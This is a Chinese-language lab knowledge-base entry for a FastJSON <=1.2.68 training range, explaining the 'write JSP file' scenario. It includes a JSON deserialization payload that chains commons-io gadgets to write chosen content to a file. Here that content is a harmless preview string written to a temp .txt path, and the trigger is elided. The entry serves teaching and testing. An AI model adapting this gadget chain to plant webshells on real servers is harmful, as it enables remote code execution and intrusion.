---
id: v168-write-jsp
title: 写入 JSP 文件
category: FastJSON <=1.2.68 文件读写
navLabel: JSP条件说明
navOrder: 21
learnOrder: 35
difficulty: 入门
affected: 原始场景
scenario: v168-write-jsp
businessEndpoint: /api/parse
businessField: prefs
summary: 用于理解“写入 Web 可访问文本文件”的条件：需要知道 Tomcat Web 根目录且应用允许访问该路径。当前安全测试只保留预览说明，不写入可执行 Webshell；真实验证以 poc-temp 临时目录写文件链为准。
source: 1.0.0
versions: <=1.2.68
---

# 写入 JSP 文件

## 概述
用于理解“写入 Web 可访问文本文件”的条件：需要知道 Tomcat Web 根目录且应用允许访问该路径。当前安全测试只保留预览说明，不写入可执行 Webshell；真实验证以 poc-temp 临时目录写文件链为准。

## 场景信息
- 版本：<=1.2.68
- 路径：需知道 Tomcat 路径
- 优点：不出网

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "x":{"@type":"com.alibaba.fastjson.JSONObject",
    "input":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"org.apache.commons.io.input.CharSequenceReader","charSequence":{"@type":"java.lang.String","val":"<% out.print("FASTJSON_SAFE_JSP_PREVIEW"); %>"},"charsetName":"UTF-8","bufferSize":1024},
    "branch":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.output.WriterOutputStream","writer":{"@type":"org.apache.commons.io.output.FileWriterWithEncoding","file":"<LEGACY_PROJECT_ROOT>/poc-temp/write/safe-preview.jsp.txt","encoding":"UTF-8","append":false},"charset":"UTF-8","bufferSize":1024,"writeImmediately":true},
    "trigger":...
  }
}
```

## 说明
本篇由 1.0.0 原项目场景「写入 JSP 文件」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v168-write-jsp`
- 默认端点：`/api/parse`
